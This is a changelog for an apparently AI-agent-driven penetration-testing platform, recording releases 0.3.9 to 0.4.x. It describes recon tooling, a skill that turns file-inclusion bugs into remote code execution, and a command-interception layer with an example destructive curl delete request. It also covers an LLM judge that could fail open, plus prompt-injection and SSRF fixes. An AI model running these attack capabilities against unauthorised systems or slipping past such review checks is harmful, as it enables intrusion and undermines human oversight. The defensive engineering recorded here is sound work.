- **Go 1.26.10** in `go.mod` (was 1.26.3), and **`golang.org/x/net` v0.62.0** (was v0.58.0), which raised x/crypto to 0.58.0, x/text to 0.43.0, x/sys to 0.49.0, x/sync to 0.24.0, x/mod to 0.41.0 and x/tools to 0.51.0 (#145).
- **Node 22 in the runtime image**: NodeSource `setup_22.x` instead of the end-of-life `setup_20.x`, matching CI and the release workflow (#143).

### Known issues

- **The secret scrub has limits**: `os.Unsetenv` changes only the Go runtime's copy, so a process running as the same user can still read `/proc/<pid>/environ` of the server (and, in Docker, of PID 1, `start.sh`). Other variables that may carry credentials, such as `ARTEX_LLM_PROXY`, are not scrubbed.
- **The LLM test and model-list endpoints still take `proxy` from the request**, so a saved key can travel through a request-supplied proxy when the base URL is plain HTTP.
- **Postgres passwords with URL-special characters** (`@`, `/`, `#`, `?`) break the `ARTEX_PG_DSN` that `docker-compose.yml` builds by interpolation, and Compose interpolates `$` in `.env`.
- **The build context includes local secrets**: `.dockerignore` does not exclude `.env`, `config.json` or `jwt.key`, so the build stage's `COPY . .` puts them in a build-stage layer of the local builder cache. They are not copied into the final image.
- **Image supply chain**: the recon tools are downloaded at pinned versions but not checksum-verified, sqlmap tracks its default branch, and the Playwright packages are installed at `@latest`. Draft #127 proposes checksum verification.
- **No Docker image is published for this release**: the release workflow's `docker` job only runs when `DOCKERHUB_ENABLED` is set, and it still downloads prebuilt binaries into `dist/` that the Dockerfile no longer uses. Build the image from the checkout with `docker compose up -d --build`.
- **CI gaps**: there is no `docker build` job. Four tests skip themselves (fresh-database or timing failures, see #9).
- **Reported and not fixed in this release**: `list_task_credentials` emits an invalid `"required": [""]` schema that strict LLM providers reject (#130), and the MCP Streamable HTTP client fails against servers that only support protocol version 2025-11-25 (#131; fix proposed in #132).

## [0.4.0] - 2026-10-23

First release of this fork. The engine underneath is still upstream's, but this tree carries a long stretch of operational work on top of it: a recon toolbox and skills, findings discipline, cost accounting, and container packaging.

### Added

- **Recon toolbox in the image**: nuclei, httpx, subfinder, katana, ffuf and dalfox installed at release-pinned versions, plus a sqlmap checkout that tracks the default branch, each smoke-tested at build time (run once, not checksum-verified), so hunt workers can call them directly (#112). Checksum verification arrives with #127.
- **Recursive recon skill** (`bbot-recon`): bbot v3.0.2 in its own virtualenv with module dependencies preinstalled. Policy-gated modes (passive seeds-only when scanners are banned, active-safe, loud only on explicit permission) and JSONL ingestion into the facts graph (#118).
- **php2shell skill**: turns a file-inclusion finding into verified RCE through the session.upload_progress chain, lab first and gated on program policy (#113).
- **Code audit and reverse-engineering skills** (#55, #77).
- **Goal ambiguity gate**: task creation rejects goals that name no target and goals under 80 characters; `[targetless]` opts out for tasks that legitimately have none (#111).
- **LLM chain hardening**: consecutive-failure escalation across the ordered profile chain, plus per-intent profile rotation with a strict round-robin (`llm_rotate`) (#111, #114).
- **Stagnation warning**: the graph overview tells a worker when it has repeated the same direction without producing findings (#111).
- **Per-task credentials vault**: accounts stored per task, agent-generated passwords allowed, injected into the worker context and managed from the task page.
- **Cost ledger**: token spend metered per call, with usage surfaced in the UI and judge/fallback calls counted separately (#71, #74).
- **Backup script and MCP health reporting** (#43, #44).
- **Ask-operator tool with environment handoff** (#45, #57).
- **DrostBench corpus and benchmark harness** (#59, #95, #96, #97, #98).
- **One database per test package**, removing cross-package test races (#82).

### Changed

- **Norma upgraded to v0.4.4**: per-task process-tree memory watchdog, UTF-8 aligned output truncation, non-interactive subprocess environments, message_delta usage recovery, and streaming fixes (#121).
- **Planner quiet mode** for less narration during long runs (#81, #88).
- **Findings discipline**: proof-basis gates, measured impact, adversarial verification and dedup rules decide what a finding must contain before it is reported (#51, #53, #63, #69).
- **Prompt-injection hardening** on seed material and MCP tool descriptions (#49).
- **Pause preserves the task timeout budget**, and paused time is frozen in the task clock (#2, #110).
- **Deadline contract** in the executor seeds (#65).
- **Task detail metrics and outcome cards** summarise a finished run (#92, #102).
- **Skill-gap and loop-contract reporting** for the planner (#104, #106); the RSI notes land as documentation in #108.

### Removed

- **In-app self-update and the automatic version check**: the update source was hard-coded to a repository that no longer exists, and its checksums came from the same release. The `selfupdate` package, the `/api/update/*` endpoints, the top-bar update badge and the "Version & Updates" settings card are gone; `start.sh` / `start.bat` now only restart the process after a crash. Upgrade with `update.sh` or a release archive. (#125, contributed by @stevenAthompson)

## [0.3.15] - 2026-10-07

### Interception

#### Added

- **Added a built-in interception rule for delete-style endpoint paths**: the previous built-in HTTP destructive rules only matched the DELETE **method**, while most applications trigger deletion via GET/POST, so calls like `curl 'http://t/api/user/delete?id=1'` would really delete target data. A new `deny` rule now covers `/delete /del /remove /unlink /erase /destroy` (the verb must be followed by a separator, so `/delivery`, `/details`, `/delta` are not falsely blocked). Existing instances get it after upgrading too; it can be disabled or deleted under "System → Command Interception".
- **Token usage of model fallback approvals can now be viewed separately**: approval calls previously had no independent metering, so usage could only be guessed. It is now metered on its own — under the "Model fallback approval" toggle in "System → Command Interception" there is a new usage card with cumulative stats for five items — calls, input, output, and cache read/write — plus a mini bar chart of daily consumption over the last 30 days.

### Vulnerability push

#### Added

- **Vulnerability findings can be pushed to IM**: a new "System → Notification Push" page lets you push scan findings to six channels: **DingTalk, Feishu, WeCom, generic Webhook, Telegram, and email**. Any number of instances per type, each with its own enable/disable, rate limiting, and filter rules.
- **Delivery timing has realtime and digest modes**: realtime mode sends each hit as it happens; digest mode merges them into one message on a global cycle (default 30 minutes), with the new count and severity distribution at the top. For "High-severity realtime, everything else digested", create two channels and configure them separately.
- **Filter rules support four dimensions**: minimum severity, restricting task / asset scope, vulnerability type keyword inclusion and exclusion (exclusion wins), and whether to receive handling-status changes (default off). Messages carry a "View details" button whose target URL comes from the global "back-link address" setting; leave it empty to omit the button.
- **Delivery history and manual resend**: lists each delivery's status, attempt count, failure reason, and channel, filterable by channel and status; failed items can be resent with one click (resending resets the retry count).
- **Channel credentials are masked on display**: Webhook URLs, signing secrets, Bot Tokens, SMTP passwords, etc. are only shown as masked values with a trailing hint; submitting the masked value unchanged means "do not modify", while clearing the input deletes the field.

#### Fixed

> This section is the outcome of a security audit round after the feature's initial release: every item was reproduced first, then fixed, then given a regression test.

- **Fixed a mask bypass via "change the target URL, keep the credentials" (Critical)**: config merging preserved the stored value for any "unmentioned key", so changing only the address while saying nothing about credentials would make the server send the real stored credentials to an arbitrary address, completely silently. Now, once the target address changes, every credential field must be stated explicitly — provide a new value, or explicitly leave it empty to indicate it is no longer needed.
- **Fixed markdown-based channels performing zero escaping of untrusted content**: vulnerability titles and summaries come from model output, and asset URLs come from scan results, so crafted titles would render as clickable external links in DingTalk / WeCom / Feishu, and image syntax would be fetched by clients at render time, leaking the reader's IP. Now everything is single-lined + markdown metacharacters are escaped, and escaping happens at each channel's render exit point rather than in the shared title function.
- **Fixed the SSRF surface of delivery addresses**: previously loopback, internal, and cloud metadata addresses were all deliverable, and the first 200 bytes of a failed response body went into `last_error` and were echoed in the delivery history, forming a semi-blind read primitive. Defenses now apply **at the dial stage**, covering DNS rebinding and rejecting cross-host redirects; loopback and link-local addresses require explicitly setting `ARTEX_NOTIFY_ALLOW_LOCAL=1`, while RFC1918 private networks are still allowed (self-hosted internal SMTP relays are common).
- **Fixed push credentials leaking through error messages**: DingTalk's `access_token`, WeCom's `key`, and Telegram's bot token all live in the URL, and on delivery failure the full URL flowed into four places: `last_error`, delivery history, server logs, and frontend messages. Now uniformly redacted, keeping only `scheme://host` and the underlying reason.
- **Fixed silent loss when a truncated digest message marked the whole batch as sent**: truncated-off vulnerabilities were neither in the message nor in the failure list, yet the delivery history showed success. Packing is now done **per whole item** — only those packed into this message are marked; the rest go back to the queue to continue in the next message without consuming retry attempts, and the message header states how many more will follow.
- **Fixed a typo in the minimum severity threshold silently disabling the filter**: when `min_severity` was mistyped as something like `hgih`, the unknown severity's ordinal was 0, the check degenerated to always-true, and users who thought they would only receive High-severity findings actually got every vulnerability poured into the group. The write path now validates the value and lists the allowed options.
- **Fixed `rate_per_min = 0` (no rate limit) being unreachable**: the storage layer silently rewrote an explicit 0 to the default, so operators who thought they had lifted rate limiting were still throttled. The default is now filled in at the API layer when the field is absent.
- **Fixed digest channels completely bypassing the token bucket**: `rate_per_min` previously had no effect at all in digest mode. The number of claimed items is now constrained by both this round's budget and an in-memory upper bound.
- **Fixed failure handling judging by the batch's maximum attempt count, dragging new deliveries down with old ones**: an old delivery retried twice would pull brand-new deliveries in the same batch into failed, permanently losing new vulnerabilities before they used a single retry. Now decided per item.
- **Fixed deliveries with unparseable snapshots in a digest batch being silently marked successful**: these items were skipped at the render stage but counted as successful along with the batch. They are now explicitly marked failed with a reason.
- **Fixed a single channel's per-round delivery count potentially exceeding the lease duration**: in multi-instance deployments, rows whose leases expired would be re-claimed, sent twice, and have their attempt counts incremented twice. The per-round cap is now derived from "lease / per-send timeout", and assertions pin down the relationship between these constants.
- **Fixed Telegram truncation potentially cutting through HTML entities**: truncation avoided half-tags but not entity fragments like `&amp`, which could make the parser reject the **entire** message. Both are now avoided.
- **Fixed the email channel treating transient SMTP failures as permanent**: greylisting `450`-style 4xx replies are temporary rejections that should be retried later, but they were all judged dead before — servers with greylisting enabled would fail every push after its first attempt. Now distinguished by the first digit of the reply code: 4xx is retryable, 5xx is permanent.
- **Fixed masked literals actually being written to the database when submitting nested structures**: object fields like `webhook.headers` can only be masked or submitted as a whole; stuffing the mask sentinel inside an object would be stored as a real value, silently breaking authentication. Such submissions are now explicitly rejected.

#### Design notes

- **The vulnerability-writing transaction does a single blind INSERT**: `notification_events` and the vulnerability are written in the same transaction, so commit guarantees atomic consistency of both. This INSERT deliberately does not read the channel table or run the user's filter rules, and is wrapped in a `SAVEPOINT` — otherwise one misconfigured filter condition could abort the transaction and keep a High-severity vulnerability out of the database.
- **Delivery uses lease-based claiming instead of long transactions**: after claiming via `FOR UPDATE SKIP LOCKED`, the row is set to `sending` and `next_attempt_at` is pushed into the future as a lease, so no database lock is held during delivery; rows left behind by a crashed process are re-claimed after the lease expires — self-healing and never retried infinitely.
- **Rate limiting does not consume the retry budget**: the token bucket computes this round's allowance first, then that many items are claimed. The reverse order would charge an attempt to deliveries blocked by the limiter, and the three-attempt budget would be burned purely by waiting before landing in failed.

### Test infrastructure

#### Fixed

- **Fixed permanent asset residue caused by the cleanup order of the company ICP attribution test case**: `defer d.Close()` ran first at function return, with `t.Cleanup` after it, so all cleanup statements ran on an already-closed connection and their errors were discarded — test assets and companies remained in the database forever and made other cases asserting on asset counts fail mysteriously. Closing the connection now also goes through `t.Cleanup`, registered first, and cleanup failures are surfaced.

### Traffic

#### Added

- **The traffic list supports content search, path / status code / length filtering, and column sorting**: the filter row supports filtering by **response content** (via the full-text index), **path**, **status code** (exact value or buckets like `2xx`), and **response length range**; column headers sort by time, status code, and response length, with the sort preference stored locally. Two new indexes were added and take effect automatically after upgrade; the Agent tool's query contract is unchanged.
- **The traffic list gains "Clear all"**: deletes all traffic records at once (ignoring the current filter), cleans up historical host directories no longer recorded in the index, and then runs a full compaction, reporting how much space was actually freed. Traffic evidence already bound to vulnerabilities lives in a separate evidence store and is unaffected.

#### Fixed

- **Fixed disk space not being freed after deleting traffic**: the index database was created without `auto_vacuum`, so the file never shrinks; the full-text index is `contentless_delete`, so `DELETE` only writes tombstones without reclaiming the original postings — deleting traffic actually made the index bigger (measured: 6MB of captured bodies → 16MB index, still 16MB after deleting everything). Newly created index databases now enable `auto_vacuum=incremental`, and after each deletion a background chunked run performs full-text index merges and incremental reclaim, gradually returning space to the system (the same scenario drops to 104KB); reclaiming releases the write lock between chunks so it does not block traffic recording.

> Upgrade note: `auto_vacuum` can only be set at database creation, so **existing instances' index databases remain in the old mode**, and incremental reclaim on them is a no-op (a notice line is printed at startup). For such databases, tombstone growth stops after upgrading, and the already-occupied space can be reclaimed once with "Clear all" — that step converts the database to incremental reclaim mode, after which everyday deletions take effect on their own.

### LLM

#### Fixed

- **Fixed custom session headers not taking effect on "one-shot LLM call" paths**: goal decomposition (round 0) and cold-node compression are one-shot calls without a transcript store, so there is no session id on the context and the gateway cannot read the header — for endpoints like opencode zen that return 400 when the header is missing, this showed up as "round 0 fails, yet subsequent planner rounds are perfectly fine". Both paths now explicitly attach a session id that is stable per exploration, which also lets token usage be correctly attributed to the corresponding exploration (previously it was not recorded at all).

### Tools

#### Fixed

- **Fixed output truncation not working for MCP and custom tools, flooding the context with large results**: MCP tool returns previously bypassed truncation entirely, while HTTP-style custom tools, because they were given an empty tool context, always used the hardcoded 6000 characters instead of the session-configured limit. Both paths now go through `actool.Capture`: truncated to the session's `MaxOutputChars` (default 30000), and when `ToolOutputDir` is configured, the full output spills to disk and only a leading excerpt plus a file pointer stays in the message.
- **Upgraded norma to v0.4.3**: the harness layer uniformly executes `CaptureOnce`, so no tool (including future ones) will overflow the context by missing truncation again.

### Deployment

#### Fixed

- **Fixed the activity stream failing to connect under reverse proxy deployments**: the SSE address was previously unconditionally assembled as `${hostname}:8787`; in deployments reverse-proxied to 443, the page loads from `https://domain/` while SSE pointed at port 8787, which is not publicly exposed, so the activity stream kept reconnecting. Now distinguished by `NODE_ENV`: production defaults to same-origin, and only `next dev` keeps `:8787` to bypass Next.js's SSE buffering; the `NEXT_PUBLIC_SSE_BASE` override remains. The README gained a reverse proxy deployment section.

### Findings

#### Fixed

- **Fixed the "By asset" view's asset list having no scrollbar after overflowing**: the outer card had only `max-height` and no definite height, so the scrolling viewport's percentage height could not resolve — with many assets the list either broke out of the card or was truncated and unscrollable. The height cap now lands directly on the asset tree's native scroll container and adapts to the window height.

### Database

#### Fixed

- **Set an upper bound on the connection pool**: `database/sql` by default does not limit how many connections the application itself may open — when the pool has no idle connection it unconditionally creates new ones, and is only rejected after hitting PostgreSQL's `max_connections` (default 100). Now capped at 32; excess queries wait for an idle connection, so the same load shows up as slower rather than errors; if `max_connections` was lowered, lower this accordingly.
- **Improved connection reuse**: `MaxIdleConns` defaults to 2, so connections beyond 2 concurrent users are closed as soon as they finish, and the next request has to redo the TCP and PostgreSQL auth handshake. The idle cap is now raised to match the total cap, plus a 30-minute connection lifetime and 5-minute idle eviction, letting the pool naturally replace long-lived bad connections.

### Contributors

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.14] - 2026-09-24

### Task list

#### Added

- **The task list gains a "Vulnerabilities" column**: shows counts bucketed by severity (Critical / High / Medium / Low), non-zero buckets colored by severity, so each task's vulnerability scale and distribution is clear at a glance.

#### Changed

- **The "Description / Goal" columns are narrower**: overly long content is ellipsized, with the full text on hover, reducing long text hogging horizontal space.

### Exploration graph and planning situation overview

#### Changed

- **Slimmed down the planning situation overview (graph_overview) and set count caps on each list**: recent facts, finished intents, pending intents, cold-area digests, and confirmed vulnerability details are all now "latest window + count fallback", with anything not shown queryable on demand; this significantly reduces per-round LLM context size and avoids context bloat in long tasks (the cold area of linked-task overviews is rate-limited as well).

#### Fixed

- **After folding cold nodes, eliminated the reverse duplicate edges between digest and finding nodes in the exploration graph**.

### Contributors

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.13] - 2026-09-19

### Asset interception

#### Added

- **Added global asset interception rules (blacklist)**: supports entering exact-match and fuzzy-match domains / IPs / URLs and CIDR ranges, with full CRUD and enable/disable for rules; the management page is under "System → Asset Interception"; fuzzy interception of government (`.gov` / `.gov.cn`) and education (`.edu` / `.edu.cn`) sites is built in by default.
- **Asset interception is wired into the execution chain**: before dispatching an intent (`add_intent`) or inserting assets (`insert_assets`), the agent first runs an interception check on the target assets — intents that hit interception are not dispatched, assets that hit interception are not inserted, and the agent gets back the asset info and the interception reason.
- **Added task-level interception / allow (whitelist) rules**: independent of global rules and effective only for this task. Evaluation order is "intercept first, then allow" — a hit on interception forbids; if interception is not hit but the task has allow rules configured and none of them match, then "testing is not allowed"; when no allow rules are configured, the whitelist is not enabled. Rules can be entered when creating a task, and added/edited/removed and enabled/disabled in the task details "Overview".
- **Task templates support preset categories and task-level interception/allow rules**: a template can save a task category and a set of task-level rules, and applying the template brings them into the new-task form.

### Operation review

#### Fixed

- **Tightened the model judge's output protocol to reduce false allows caused by truncation**: lowered the verdict comment cap from 500 Chinese characters to 120 and enforced "output JSON only, no preamble or code blocks", avoiding cases where a verdict truncated by `MaxTokens` becomes unparseable and is then allowed per the model-failure policy (fail-open).

### Task archiving

#### Fixed

- **Archiving now skips symbolic links instead of failing the whole package**: the archive format end-to-end only supports regular files and directories, and previously any symbolic link in the working directory failed the entire task archive; now the link is skipped with a log entry and the remaining files archive normally (links are not followed, and nothing escapes the directory tree).

### Accounts and compliance

#### Added

- **Added a "Terms of use and disclaimer" dialog before login**: login requires checking the consent box.

### License and dependencies

#### Changed

- **The project is now under the AGPL-3.0 open source license**, and the README's license and disclaimer sections were improved.
- **Upgraded norma to v0.4.1**.

### Contributors

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.12] - 2026-09-17

### Exploration chain broadcast board

#### Added

- **The task details page gains an "Exploration chain broadcast board"** (#144): presents the task's exploration nodes (start/goal/intent/fact/vulnerability/hint/compaction) as a timeline stream, with type filtering, keyword search, ascending/descending order, pagination, and auto-refresh; while on "page one, newest first" it is a live position that refreshes every round, and leaving it only accumulates an unread count without disturbing your reading, with a one-click "N new broadcasts · back to latest" return. Grouped by day, so even when paging through long tasks you can tell "which day this was".
- **Each broadcast board row shows the node id** (#145), making it easier to cross-reference the exploration graph and locate specific nodes.
- **Broadcast board node details expand to show upstream/downstream and anchored assets** (#147): expanding a broadcast shows the node's upstream (where it came from) / downstream (what it produced) relationships; hovering a related entry pops up the corresponding node's card (type/status/source/time/summary/payload excerpt); and also lists the assets anchored to that node (type label + identifiable text). The related data is delivered along with the broadcast page, so expanding sends no extra requests.
- **Broadcast board search supports filtering by node id** (#150): in addition to "content / source", the search box now matches node ids — enter a plain number or the "#41" form shown in the UI to precisely locate the corresponding node.

### Intent management

#### Added

- **Intent deletion supports "soft delete / hard delete" modes** (#149): Open, Running, and Paused intents can all be deleted, and deletion requires a reason; the mode is chosen in the confirmation dialog.
  - **Soft delete (default)**: the intent is set to "Deleted" with the reason recorded in a dedicated field; the intent node and all its outputs and lineage are preserved.
  - **Hard delete**: physically removes the intent plus its exclusive descendant nodes "supported only by it" (cascading along output / intent chains to the leaves), avoiding orphaned data; the deleted intent's token metering is archived by its original date; shared nodes (still referenced by other intents), goals, and task root facts are all preserved, and the hard-delete dialog shows the expected number of cascade-affected nodes.

  Both modes notify the planner "this intent was deleted by the user + reason" and trigger re-planning accordingly.

### Operation review

#### Added

- **Approval records support filtering by status and decision source** (#139): filter approval records by approval status and decision source to quickly locate target records.

#### Fixed

- **Pending approval requests now load independently of history pagination** (#133): pending requests are no longer affected by history list pagination and remain fully visible while browsing history.

### Agent

#### Changed

- **The Worker role description was reworded to generic cybersecurity platform phrasing** (#138).

#### Fixed

- **Fixed cold-node compression never triggering**: the per-task planner is now wired to the Compactor; cold-node compression (cold-digest) previously never ran because it was never connected, and now works again.

### Chat

#### Added

- **Chat supports @-referencing multiple record types with scroll pagination** (#135): you can @-reference several types of records in chat, and the reference candidates load with scroll pagination.

#### Fixed

- **Long message bubbles are constrained within the conversation panel** (#137): overly long message bubbles no longer overflow the conversation area.
- **Fixed "missing uploaded file" when uploading a file before the new conversation was created**: the Composer's file selection now snapshots the `FileList` into an array before clearing the input, then calls back; previously, the draft state had to asynchronously create the conversation first, and when execution resumed, the `FileList` live-bound to the input had already been cleared, so the upload lacked the file field and the backend returned 400.

### Traffic

#### Fixed

- **The traffic recording proxy now listens on 127.0.0.1 by default** (#129, #130): prevents the open proxy from being exposed on other network interfaces under the default configuration.

### Web

#### Fixed

- **Fixed the static-export task list page losing the global header**.
- **Filled in the demo vulnerability details page's associated-traffic mock, fixing a white screen**.

### Contributors

- [@Autumn-27](https://github.com/Autumn-27)
- [@RuoJi6](https://github.com/RuoJi6)
- [@dingpotian](https://github.com/dingpotian)

## [0.3.11] - 2026-09-15

### Operation review

#### Added

- **Approval records support source locating** (#125): clicking an approval record's "Source" jumps back to the exact tool execution that triggered that approval — opens the original full conversation, auto-paginates to the target position, expands the command and result in place, and centers and highlights them in the scroll area while surrounding messages stay readable; automatic adjustment stops when the user scrolls manually. Across plain conversations, task Workers, planner, and main agent segmented conversations, locating is precise via the persisted `tool_use_id` and task mapping (a new scoped call-ID index); when missing, duplicated, or ambiguous, it explicitly says so instead of jumping to another execution. A clear notice is given when the conversation was deleted or the task archive/records are missing.
- **Approval records support pagination** (#115).

#### Changed

- **Slimmed down model review input** (#124, #125): the model review (the LLM judge after no rule matches) input converges to a versioned JSON of "the current full tool call + explicitly selected brief background + the local working directory". The background only takes real user messages (the current user message of the chat / task main agent); Workers no longer attach intent summaries, and backgrounds inherited from parent agents are cleared; the planner and auto-triggered sessions do not fabricate user messages. Task descriptions, goals, operation constraints, global exploration situation, historical calls, and full Worker intents are no longer attached — these are still used as before for agent execution and independent session audits, just not fed into operation review. All verdicts must output JSON `decision`/`comment`, and the comment must include "the actual operation, the consequences if it succeeds, and the matched rule"; instructions in parameters or background cannot change the review policy. A snapshot and fingerprint of the actual input sent to the model is saved; old-version snapshots are kept and labeled with their version, and old inputs are not reconstructed from current data.

#### Fixed

- **Model verdicts wrapped in code blocks are no longer silently allowed** (#126): if the verdict JSON returned by the model is wrapped in ``` code fences, the previous parse failure would be silently allowed via the model-failure policy; now the code fence is stripped before parsing, and only a still-failing parse falls back to the configured failure policy.

### Agent

#### Added

- **Added experimental noa context compression** (norma upgraded to v0.4.0): an experimental feature toggleable in system settings, off by default. When enabled, noa (model-driven context compression) takes over context compression for the four agent types — main agent, planner, Worker, and chat — replacing the built-in compression; compression originals are persisted to an archive, centrally under `<workDir>/noa/<session ID>/` (not scattered across task directories), one globally unique directory per session ID. If integration fails it automatically falls back to built-in compression without interrupting real tasks; the toggle is read once per run, so switching only affects runs started afterwards.

#### Fixed

- **Exploration graph tools now refuse instead of nil-crashing when there is no task context**: calling exploration-graph-related tools from a non-task context returns a clear error instead of crashing on a nil store dereference.

### MCP

#### Added

- **Support for legacy SSE MCP servers** (#117): compatible with MCP servers that only provide the legacy SSE transport.

### Traffic

#### Fixed

- **Traffic search host matching is now port-aware** (#114): `traffic_search` host matching now includes the port, preventing records of the same host on different ports from cross-talking.
- **A `traffic_search` description migration error no longer interrupts subsequent reporter migrations**: a single migration failure is isolated and does not affect later migrations.

### Web

#### Changed

- **Added dividers between task retest vulnerability options** (#122): separators between retest vulnerability choices for clearer visuals.

#### Fixed

- **Fixed the demo task details page crashing entirely**: in mock mode, the task details "Sessions" tab fetches `GET /api/tasks/<id>/side-questions` (side question history), but the mock handler has no such route, and the read fallback returned `[]` per "path ending in s means collection", leaving `data.items` as `undefined`; the side-question hook's `merge()` iterating over it threw `TypeError: t is not iterable`; the exception occurred in `setItems`' updater and was re-thrown by React deferred to the render phase, so the caller's `catch` could not catch it and the whole page was taken over by the error boundary showing "This page couldn't load". The mock handler now explicitly returns an empty side-question history, and `sideAPI.history` also normalizes the return value (any non-array `items` becomes `[]`) as defense in depth.

### Contributors

- [@Autumn-27](https://github.com/Autumn-27)
- [@RuoJi6](https://github.com/RuoJi6)

## [0.3.10] - 2026-09-13

### Network

#### Added

- **Web search gains an official DeepSeek source**: it directly reuses the currently active LLM configuration. It differs in nature from the other three sources — DeepSeek has no directly callable search API; search exists only inside its Anthropic-compatible API (the `web_search_20250305` server-side tool), executed by DeepSeek's servers. Therefore it **only supports the official DeepSeek endpoint + the anthropic protocol** (OpenAI-protocol endpoints outright reject server-side tools), and each search **consumes an extra model call**, the request **does not go through the search egress proxy**, and **is not counted in traffic records**; results contain **only titles and links** (no snippets — WebFetch fetches the body when needed). The settings page documents these limits but **does not validate or block**; whether they are met is up to the user to confirm, and the "Test search" button runs a real query to verify.

### Agent

#### Added

- **Workers gain cross-work lookback**: new `search_all_worker_traces` (no need to know the intent_id first — globally keyword-searches the execution processes of all works in this task for matching steps) and `get_worker_trace` (after locking onto a work, lists its step stream, searches in place by keyword, and fetches full content by step_id), used to reuse observations other works saw but never wrote into facts, avoiding duplicate work.
- **`node_detail` is delegated to workers**: paired with the lookback tools above, once a worker has an intent_id / node id it can directly query that node's full details.
- **Planning rounds triggered by `add_hint` are now explicitly broadcast**: previously, new hints were only folded into the situation overview for the planner to discover on its own; now one `add_hint` records a trigger for the planner like "human added N strategic hints: …" (a batch counts as one, no per-item spam), and the planner is explicitly told "this round was triggered by new hints" and sees the hint content directly.

#### Changed

- **The global situation prompt now uses a "loosen up" tone**: encouraging exploratory divergence and timely reporting of cross-intent clues, rather than premature convergence.
- **Streamlined the worker boundary wording**: a first setback does not mean fully explored — focus on "exhaust the bypass methods within this intent before concluding".
- `insert_assets` removes the per-asset `related` parameter: its only effect was deciding whether to add the asset to this task's scope, and the value was never persisted (re-registering the same asset voids it, and the UI cannot show what was judged unrelated) — in practice it just made the model do one more judgment that nothing kept.
- **The test scope (`task_scope`) is no longer affected by the asset coverage toggle**: `insert_assets`' automatic scope insertion (`source='auto'`) runs regardless of whether coverage is enabled, and `add_task_scope` is always provided to the planner / in-task main agent / goal-decomposition agent. Scope is the task's authorization boundary and the filter baseline for asset queries; the coverage toggle should only decide whether to use it as the denominator for metrics, not whether to accumulate scope itself. Previously, turning coverage off disabled both the `auto` and `agent` write paths, leaving `task_scope` with only manually added rows. `list_untested_assets` is still hidden when coverage is off (it is itself a pure coverage view).

#### Fixed

- **Fixed assets crossing over between tasks** (#59): `list_assets` previously hardcoded the task id to 0 and raw-queried the entire shared asset database, and the model had no way to write scope filters, so assets from other tasks (especially IPs) were treated as this task's targets and testing went astray. Now it only returns assets within the test scope (`task_scope`) of [this task and directly linked tasks], matched by **ownership** rather than literal value: with a root domain in scope, all of its subdomains/services/endpoints are reachable; with a CIDR range in scope, hosts and services inside it are reachable; fetching an out-of-scope asset directly by id likewise fails. Non-task contexts (Auto/pentest) have no scope to rely on and still fall back to the whole database. Also fixed the ownership blind spot where direct-IP hosts (e.g. `http://1.2.3.4/api`) could not be matched by CIDR scopes. The UI's "Test assets" view (filtered by task producer) is unaffected.
- **Fixed the worker cross-work lookback tools being accidentally removed**: after `search_all_worker_traces` / `get_worker_trace` (and `node_detail`) were added to the worker default toolset, an old "narrow the worker tool surface" migration unbound them again at startup, so workers could not actually get these tools. They have been removed from that unbind list, and databases that already ran the old migration get a one-time re-binding to worker.
- **Fixed `/btw` side questions occasionally failing to persist**: the side_question checkpoint now strips the NUL (`\u0000`) escape that JSONB does not support before writing, avoiding write errors for content containing that character.

### Triggers

#### Fixed

- **Merged trigger sessions deduplicate task descriptions/goals per task**: when multiple tasks are merged into one trigger, the same task's description/goal is no longer repeatedly concatenated into the message, avoiding long goals stacking up and blowing up the context.

### Contributors

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.9] - 2026-09-11

### Agent

#### Added

- The in-task main agent supports **multiple sessions**: create, switch, and independently reset context; every session is interactive.
- Supports persistent `/btw` **side questions**: ask without interrupting the main line; Q&A is persisted and survives restarts.
- `spawn_task` adds `source_task_ids`, letting new tasks **read-only inherit** assets and findings from source tasks.

#### Changed

- Disabled workers' cross-engagement memory and narrowed their default tool surface: reading context and cross-work retrospection are planning duties; workers only handle execution and write-back of a single intent.
- Streamlined the worker default prompt; `get_worker_output` dropped the `terminated` and `worker_name` fields; streamlined the `insert_assets` / `list_assets` descriptions.

#### Fixed

- Fixed works being cut short by **idle-spin rounds**: the model sometimes spends an entire round outputting only thinking, with neither content nor tool calls, and the harness sees a natural end (`end_turn` with no `tool_use`), finishing directly as `completed` + empty summary — an unfinished intent breaks halfway, showing up as "the task ended normally but with no written summary". None of the five LLM retry layers can reach it: it is not an error; the same-provider safe-window retry's entry point is "stream failure"; circuit breaking judges success directly when `err == nil`; intent rerun only recognizes `model_error`; the SDK's empty-response retry cannot reach it either, because that layer judges emptiness by "whether any event was yielded", and thinking deltas are themselves events. Now the work's Stop hook recognizes this kind of round and injects a continue instruction, letting the model carry its already-produced thinking into the next step — deliberately not "resend as-is", because such idle spins are usually determined by the prompt and context shape, a stable behavior rather than a random glitch, and resending would just make the model think it all over again.
- The count reuses the **empty-response retry count** from the LLM page's "Retry & Backoff" (both answer "the model finished but produced nothing of substance", just with different criteria and means), default 2, and `-1` turns it off, reverting to the previous "idle spin means wrap up" behavior. It is a **total** cap per intent, not a consecutive count: the harness itself already limits consecutive idle spins to one push, and the quota only refreshes after a real tool round, so this number guards against "tool → idle spin → push → tool → idle spin" loops burning through the intent budget. When triggered, the log records `[work <worker> · #<intent>] idle-spin round…injecting continue instruction (n/N)`.
- Fixed the `/btw` context budget and input layout in long conversations; insecure contexts (non-HTTPS access) degrade how side-question request IDs are generated.

### Traffic

#### Added

- Vulnerabilities support **linking multiple traffic evidence items**, sortable, with notes, and distinguished by role (request/response/corroboration).
- The report agent **automatically links** relevant traffic evidence before writing the report.
- Added an Agent **traffic binding toggle**, and completed the evidence handoff between agents.

### Tasks

#### Added

- Supports **session-level vulnerability retesting**: retests run in independent agent sessions, with run status shown in lists and details.

### Interception

#### Added

- Approval records gain **details and execution audit**: view the tool request context, model/rule initial verdicts, execution output, and parameter fingerprints.

### Assets

#### Added

- Task test assets support **DSL search**.

### LLM

#### Fixed

- Fixed the test connection not resending custom session headers, which made opencode zen return 400.

### Network

#### Added

- MCP's HTTP transport supports **skipping TLS certificate verification**, making it easier to connect services with self-signed certificates.

### UI

#### Added

- The session list is grouped by agent, supports expand/collapse and independent pinning; conversations support filtering by agent.
- The attack chain graph renders compaction (digest) nodes and collapses their members.

#### Fixed

- Fixed the white screen caused by out-of-sync login credentials.
- The interception notice wording now explicitly marks it as "platform control", avoiding being misread as target-side defense.

### Deployment and updates

#### Added

